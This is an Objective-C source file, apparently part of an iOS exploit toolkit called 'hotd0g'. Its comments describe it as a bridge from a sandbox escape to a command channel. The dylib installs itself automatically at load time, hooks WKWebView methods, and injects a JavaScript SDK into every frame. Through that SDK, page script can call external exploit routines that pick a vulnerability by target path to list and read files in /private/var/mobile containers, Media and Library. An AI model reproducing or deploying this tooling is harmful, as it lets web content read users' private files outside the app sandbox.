/**
 * Hotd0gBridge.m — hotd0g 沙箱逃逸 → 青鸟命令通道
 *
 * 设计要点（都是实测踩过坑之后定下来的）：
 *   1) 安装时机：+load（同步，早于 App main） + __attribute__((constructor))
 *      两个都调 hd_bridge_install()，内部 dispatch_once 幂等。
 *      原版只用 constructor + dispatch_async(main_queue) 会晚于 SwiftUI 建 WebView。
 *   2) WebKit 是系统私有框架，dylib 加载时可能还没进来 → 先 dlopen 再 NSClassFromString。
 *   3) hook 三个点：initWithFrame:configuration: / setNavigationDelegate: / page 加载完成
 *      任一处命中即可完成注入。
 *   4) 幂等：WKUserContentController 与 WKWebView 各用一张 weak 表记录。
 *   5) 回填结果走 base64，避免 JSON 字符串转义的坑。
 */

#import "Hotd0gBridge.h"
#import "Hotd0gShim.h"
#import <objc/runtime.h>
#import <objc/message.h>
#import <UIKit/UIKit.h>
#import <pthread.h>
#import <dlfcn.h>

static NSString *const kHandlerName = @"hotd0g";

#pragma mark - 结果序列化

static NSString *JSONFrom(NSDictionary *d) {
    if (!d) return @"{\"ok\":false,\"error\":\"null-result\"}";
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    for (id k in d) {
        id v = d[k];
        if ([v isKindOfClass:[NSData class]]) {
            out[k] = [((NSData *)v) base64EncodedStringWithOptions:0];
        } else if ([v isKindOfClass:[NSArray class]] || [v isKindOfClass:[NSDictionary class]]
                   || [v isKindOfClass:[NSString class]] || [v isKindOfClass:[NSNumber class]]
                   || v == [NSNull null]) {
            out[k] = v;
        } else {
            out[k] = [v description];
        }
    }
    NSData *j = [NSJSONSerialization dataWithJSONObject:out options:0 error:nil];
    if (!j) return @"{\"ok\":false,\"error\":\"serialize-failed\"}";
    return [[NSString alloc] initWithData:j encoding:NSUTF8StringEncoding];
}

#pragma mark - 命令分派

extern NSDictionary *hd_inode_sweep(unsigned long long, double);

static NSString *Normalize(NSString *p) {
    if (!p || ![p isKindOfClass:[NSString class]] || p.length == 0) return nil;
    if ([p hasPrefix:@"/var/"]) return [@"/private" stringByAppendingString:p];
    return p;
}

/// 按目标路径自动选漏洞路线
static NSDictionary *GrantFor(NSString *path) {
    NSString *n = Normalize(path);
    if (!n) return @{ @"ok": @NO, @"error": @"bad-path" };

    NSDictionary *r = nil;
    if ([n hasPrefix:@"/private/var/mobile/Containers/"] ||
        [n hasPrefix:@"/private/var/mobile/Media"]) {
        r = hd_photos_grant(n);
        if (r && [r[@"ok"] boolValue]) return r;
    }
    if ([n hasPrefix:@"/private/var/mobile/Library"]) {
        r = hd_fid_grant(n);
        if (r && [r[@"ok"] boolValue]) return r;
    }
    r = hd_grant(n);
    if (r && [r[@"ok"] boolValue]) return r;
    return r ?: @{ @"ok": @NO, @"error": @"grant-failed" };
}

static NSString *ResolvedPath(NSDictionary *g, NSString *fallback) {
    id v = g[@"url"] ?: g[@"resolved"] ?: g[@"path"];
    if ([v isKindOfClass:[NSString class]] && [((NSString *)v) length]) return v;
    return fallback;
}

NSString *hd_bridge_dispatch(NSString *cmdJson) {
    @autoreleasepool {
        NSData *d = [cmdJson dataUsingEncoding:NSUTF8StringEncoding];
        NSDictionary *req = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
        if (![req isKindOfClass:[NSDictionary class]])
            return @"{\"ok\":false,\"error\":\"bad-json\"}";

        NSString *cmd = req[@"cmd"] ?: @"";
        NSString *path = req[@"path"] ?: @"";
        NSLog(@"[hotd0g-bridge] dispatch cmd=%@ path=%@", cmd, path);

        if ([cmd isEqualToString:@"connect"])  return JSONFrom(hd_connect());
        if ([cmd isEqualToString:@"identity"]) return JSONFrom(hd_identity());

        if ([cmd isEqualToString:@"grant"])  return JSONFrom(GrantFor(path));

        if ([cmd isEqualToString:@"status"]) {
            NSDictionary *g = GrantFor(path);
            if (![g[@"ok"] boolValue]) return JSONFrom(g);
            return JSONFrom(hd_status(ResolvedPath(g, path)));
        }
        if ([cmd isEqualToString:@"list"]) {
            NSDictionary *g = GrantFor(path);
            if (![g[@"ok"] boolValue]) return JSONFrom(g);
            NSMutableDictionary *out = [NSMutableDictionary dictionaryWithDictionary:hd_list(ResolvedPath(g, path))];
            out[@"grantToken"] = g[@"tokenClass"] ?: @"unknown";
            out[@"resolved"]   = ResolvedPath(g, path);
            return JSONFrom(out);
        }
        if ([cmd isEqualToString:@"read"]) {
            NSDictionary *g = GrantFor(path);
            if (![g[@"ok"] boolValue]) return JSONFrom(g);
            unsigned long long off = [req[@"offset"] unsignedLongLongValue];
            unsigned long long mx  = [req[@"max"] unsignedLongLongValue];
            if (!mx) mx = 256 * 1024;
            return JSONFrom(hd_read(ResolvedPath(g, path), off, mx));
        }
        if ([cmd isEqualToString:@"sweep"]) {
            unsigned long long n = [req[@"maxInodes"] unsignedLongLongValue];
            double secs = [req[@"seconds"] doubleValue];
            if (!n) n = 4096;
            if (secs <= 0) secs = 3.0;
            return JSONFrom(hd_inode_sweep(n, secs));
        }
        return @"{\"ok\":false,\"error\":\"unknown-cmd\"}";
    }
}

#pragma mark - WKScriptMessageHandler

@interface HDMessageHandler : NSObject <WKScriptMessageHandler>
@end

@implementation HDMessageHandler
- (void)userContentController:(WKUserContentController *)ucc
      didReceiveScriptMessage:(WKScriptMessage *)msg {
    @autoreleasepool {
        id body = msg.body;
        NSString *json = nil;
        if ([body isKindOfClass:[NSString class]]) json = body;
        else if ([body isKindOfClass:[NSDictionary class]]) {
            NSData *d = [NSJSONSerialization dataWithJSONObject:body options:0 error:nil];
            json = d ? [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding] : nil;
        }
        if (!json) return;

        NSString *res = hd_bridge_dispatch(json);
        if (!res) res = @"{\"ok\":false,\"error\":\"null\"}";

        NSData *resData = [res dataUsingEncoding:NSUTF8StringEncoding];
        NSString *b64 = [resData base64EncodedStringWithOptions:0];

        NSString *js = [NSString stringWithFormat:
            @"(function(){try{"
            "var s=atob(\"%@\");"
            "var u=new Uint8Array(s.length);"
            "for(var i=0;i<s.length;i++){u[i]=s.charCodeAt(i);}"
            "var t=new TextDecoder('utf-8').decode(u);"
            "window.__HOTD0G_RESULT__=JSON.parse(t);"
            "}catch(e){"
            "window.__HOTD0G_RESULT__={ok:false,error:('decode:'+e.message)};"
            "}})();",
            b64];

        WKWebView *wv = msg.webView;
        dispatch_async(dispatch_get_main_queue(), ^{
            [wv evaluateJavaScript:js completionHandler:nil];
        });
    }
}
@end

#pragma mark - SDK 源码

static NSString *Hotd0gSDKSource(void) {
    return @"(function(){"
            "if(window.hotd0g){window.__HOTD0G_READY__=1;return;}"
            "function call(p){"
            "  return new Promise(function(res,rej){"
            "    try{"
            "      if(!window.webkit||!window.webkit.messageHandlers||!window.webkit.messageHandlers.hotd0g){rej(new Error('no-handler'));return;}"
            "      window.__HOTD0G_RESULT__=null;"
            "      window.webkit.messageHandlers.hotd0g.postMessage(p);"
            "      var n=0;"
            "      var t=setInterval(function(){"
            "        n++;"
            "        if(window.__HOTD0G_RESULT__){clearInterval(t);res(window.__HOTD0G_RESULT__);}"
            "        else if(n>160){clearInterval(t);rej(new Error('timeout'));}"
            "      },50);"
            "    }catch(e){rej(e);}"
            "  });"
            "}"
            "window.hotd0g={"
            "  connect:function(){return call({cmd:'connect'});},"
            "  identity:function(){return call({cmd:'identity'});},"
            "  grant:function(p){return call({cmd:'grant',path:p});},"
            "  status:function(p){return call({cmd:'status',path:p});},"
            "  list:function(p){return call({cmd:'list',path:p});},"
            "  read:function(p,o,m){return call({cmd:'read',path:p,offset:o||0,max:m||0});},"
            "  sweep:function(n,s){return call({cmd:'sweep',maxInodes:n||4096,seconds:s||3});}"
            "};"
            "window.__HOTD0G_READY__=1;"
            "})();";
}

#pragma mark - 注入

static HDMessageHandler *gHandler = nil;
static NSHashTable *gHookedCtrl = nil;   // WKUserContentController
static NSHashTable *gHookedView = nil;   // WKWebView

/// 幂等地给一个已存在的 WKWebView 挂 handler + 注入 SDK
static void AttachToWebView(WKWebView *wv) {
    if (!wv) return;

    static dispatch_once_t onceT;
    dispatch_once(&onceT, ^{
        gHookedCtrl = [NSHashTable weakObjectsHashTable];
        gHookedView = [NSHashTable weakObjectsHashTable];
        gHandler    = [HDMessageHandler new];
    });

    if ([gHookedView containsObject:wv]) return;

    @try {
        WKWebViewConfiguration *cfg = wv.configuration;
        if (!cfg) { NSLog(@"[hotd0g-bridge] attach: cfg nil"); return; }
        WKUserContentController *ucc = cfg.userContentController;
        if (!ucc) {
            ucc = [WKUserContentController new];
            cfg.userContentController = ucc;
        }

        if (![gHookedCtrl containsObject:ucc]) {
            @try {
                [ucc addScriptMessageHandler:gHandler name:kHandlerName];
                [gHookedCtrl addObject:ucc];
                NSLog(@"[hotd0g-bridge] handler added");
            } @catch (NSException *e) {
                NSLog(@"[hotd0g-bridge] addScriptMessageHandler failed: %@", e.reason);
            }
        }

        WKUserScript *us = [[WKUserScript alloc]
            initWithSource:Hotd0gSDKSource()
            injectionTime:WKUserScriptInjectionTimeAtDocumentStart
            forMainFrameOnly:NO];
        [ucc addUserScript:us];
        [gHookedView addObject:wv];
        NSLog(@"[hotd0g-bridge] attached (userscript added)");

        // 页面可能已经加载过 → 立刻补注入一次
        dispatch_async(dispatch_get_main_queue(), ^{
            [wv evaluateJavaScript:Hotd0gSDKSource() completionHandler:^(id r, NSError *e) {
                NSLog(@"[hotd0g-bridge] retro-inject: %@", e ? e.localizedDescription : @"ok");
            }];
        });
    } @catch (NSException *e) {
        NSLog(@"[hotd0g-bridge] attach failed: %@", e);
    }
}

/// hook WKWebView 的三个关键点
static void HookWebView(Class wkCls) {
    if (!wkCls) return;

    // 1) initWithFrame:configuration:
    SEL sInit = NSSelectorFromString(@"initWithFrame:configuration:");
    Method mInit = class_getInstanceMethod(wkCls, sInit);
    if (mInit) {
        IMP oInit = method_getImplementation(mInit);
        __block IMP oInitImp = oInit;
        IMP nInit = imp_implementationWithBlock(^id(id self, CGRect frame, WKWebViewConfiguration *cfg) {
            id (*fp)(id, SEL, CGRect, WKWebViewConfiguration *) = (void *)oInitImp;
            id wv = fp(self, sInit, frame, cfg);
            @try { AttachToWebView((WKWebView *)wv); } @catch (NSException *e) {}
            return wv;
        });
        method_setImplementation(mInit, nInit);
        NSLog(@"[hotd0g-bridge] hooked initWithFrame:configuration:");
    } else {
        NSLog(@"[hotd0g-bridge] initWithFrame:configuration: NOT FOUND");
    }

    // 2) setNavigationDelegate:（壳必调，兜底）
    SEL sNav = NSSelectorFromString(@"setNavigationDelegate:");
    Method mNav = class_getInstanceMethod(wkCls, sNav);
    if (mNav) {
        IMP oNav = method_getImplementation(mNav);
        __block IMP oNavImp = oNav;
        IMP nNav = imp_implementationWithBlock(^void(id self, id delegate) {
            void (*fp)(id, SEL, id) = (void *)oNavImp;
            fp(self, sNav, delegate);
            @try { AttachToWebView((WKWebView *)self); } @catch (NSException *e) {}
        });
        method_setImplementation(mNav, nNav);
        NSLog(@"[hotd0g-bridge] hooked setNavigationDelegate:");
    }

    // 3) loadRequest:（最后兜底：真正开始导航时一定经过这里）
    SEL sLoad = NSSelectorFromString(@"loadRequest:");
    Method mLoad = class_getInstanceMethod(wkCls, sLoad);
    if (mLoad) {
        IMP oLoad = method_getImplementation(mLoad);
        __block IMP oLoadImp = oLoad;
        IMP nLoad = imp_implementationWithBlock(^id(id self, NSURLRequest *req) {
            @try { AttachToWebView((WKWebView *)self); } @catch (NSException *e) {}
            id (*fp)(id, SEL, NSURLRequest *) = (void *)oLoadImp;
            return fp(self, sLoad, req);
        });
        method_setImplementation(mLoad, nLoad);
        NSLog(@"[hotd0g-bridge] hooked loadRequest:");
    }
}

#pragma mark - 安装

void hd_bridge_install(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        @autoreleasepool {
            hd_set_logger(^(NSString *line) {
                NSLog(@"[hotd0g] %@", line);
            });

            Class wk = NSClassFromString(@"WKWebView");
            if (!wk) {
                static const char *paths[] = {
                    "/System/Library/Frameworks/WebKit.framework/WebKit",
                    "/System/Library/PrivateFrameworks/WebKit.framework/WebKit",
                    NULL
                };
                for (int i = 0; paths[i]; i++) {
                    if (dlopen(paths[i], RTLD_NOW)) {
                        NSLog(@"[hotd0g-bridge] dlopen %s ok", paths[i]);
                        wk = NSClassFromString(@"WKWebView");
                        if (wk) break;
                    } else {
                        NSLog(@"[hotd0g-bridge] dlopen %s: %s", paths[i], dlerror());
                    }
                }
            }

            if (wk) {
                HookWebView(wk);
            } else {
                NSLog(@"[hotd0g-bridge] WKWebView missing, retry on launch");
                [[NSNotificationCenter defaultCenter]
                    addObserverForName:UIApplicationDidFinishLaunchingNotification
                                object:nil queue:[NSOperationQueue mainQueue]
                            usingBlock:^(NSNotification *n) {
                    dlopen("/System/Library/Frameworks/WebKit.framework/WebKit", RTLD_NOW);
                    Class wk2 = NSClassFromString(@"WKWebView");
                    if (wk2) HookWebView(wk2);
                    else NSLog(@"[hotd0g-bridge] WKWebView still missing after launch");
                }];
            }

            // 后台预热 XPC
            dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
                @try {
                    NSDictionary *c = hd_connect();
                    NSLog(@"[hotd0g-bridge] prewarm: %@", c[@"control"] ?: c[@"error"]);
                } @catch (NSException *e) {
                    NSLog(@"[hotd0g-bridge] prewarm failed: %@", e.reason);
                }
            });
        }
    });
}

#pragma mark - 自动安装

/* 双保险：+load 最早（早于 main），constructor 次之。
   两个都调 hd_bridge_install()，dispatch_once 保证只跑一次。 */
@interface Hotd0gLoadAnchor : NSObject
@end

@implementation Hotd0gLoadAnchor
+ (void)load {
    @autoreleasepool { hd_bridge_install(); }
}
@end

__attribute__((constructor))
static void Hotd0gBridgeAutoInstall(void) {
    @autoreleasepool { hd_bridge_install(); }
}
